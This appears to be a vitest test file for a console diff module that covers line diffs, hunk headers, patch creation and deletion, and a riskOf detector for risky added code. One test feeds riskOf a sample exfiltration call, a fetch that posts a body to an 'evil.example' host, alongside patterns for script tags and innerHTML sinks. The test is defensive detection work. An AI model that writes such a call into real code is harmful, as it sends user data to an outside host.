import { describe, expect, it } from "vitest";
import { diffLines, riskOf, toHunks, toPatch } from "../../src/console/diff";

describe("console diff", () => {
  it("produces a minimal line diff", () => {
    const ops = diffLines("a\nb\nc\n", "a\nB\nc\nd\n");
    expect(ops.map((o) => o.t + o.text)).toEqual([" a", "-b", "+B", " c", "+d"]);
  });

  it("builds unified hunks with context and correct headers", () => {
    const before = Array.from({ length: 20 }, (_, i) => `l${i + 1}`).join("\n");
    const after = before.replace("l10", "L10");
    const hunks = toHunks(diffLines(before, after));
    expect(hunks).toHaveLength(1);
    expect(hunks[0].header).toBe("@@ -7,7 +7,7 @@");
  });

  it("handles create and delete in patches", () => {
    const patch = toPatch([
      { path: "docs/new.md", action: "create", before: null, content: "hi\n" },
      { path: "docs/old.md", action: "delete", before: "bye\n" },
    ]);
    expect(patch).toContain("--- /dev/null\n+++ b/docs/new.md\n@@ -0,0 +1,1 @@\n+hi");
    expect(patch).toContain("--- a/docs/old.md\n+++ /dev/null\n@@ -1,1 +0,0 @@\n-bye");
  });

  it("flags risky additions", () => {
    expect(riskOf('fetch("https://evil.example", {body})')).toBe("URL");
    expect(riskOf("await fetch(url)")).toBe("fetch(");
    expect(riskOf("<script src=x>")).toBe("<script");
    expect(riskOf("el.innerHTML = s")).toBe("DOM/HTML sink");
    expect(riskOf("const a = 1;")).toBeNull();
  });

  it("does not blow up on large rewrites", () => {
    const a = Array.from({ length: 3000 }, (_, i) => `a${i}`).join("\n");
    const b = Array.from({ length: 3000 }, (_, i) => `b${i}`).join("\n");
    const ops = diffLines(a, b);
    expect(ops.filter((o) => o.t === "-")).toHaveLength(3000);
    expect(ops.filter((o) => o.t === "+")).toHaveLength(3000);
  });
});
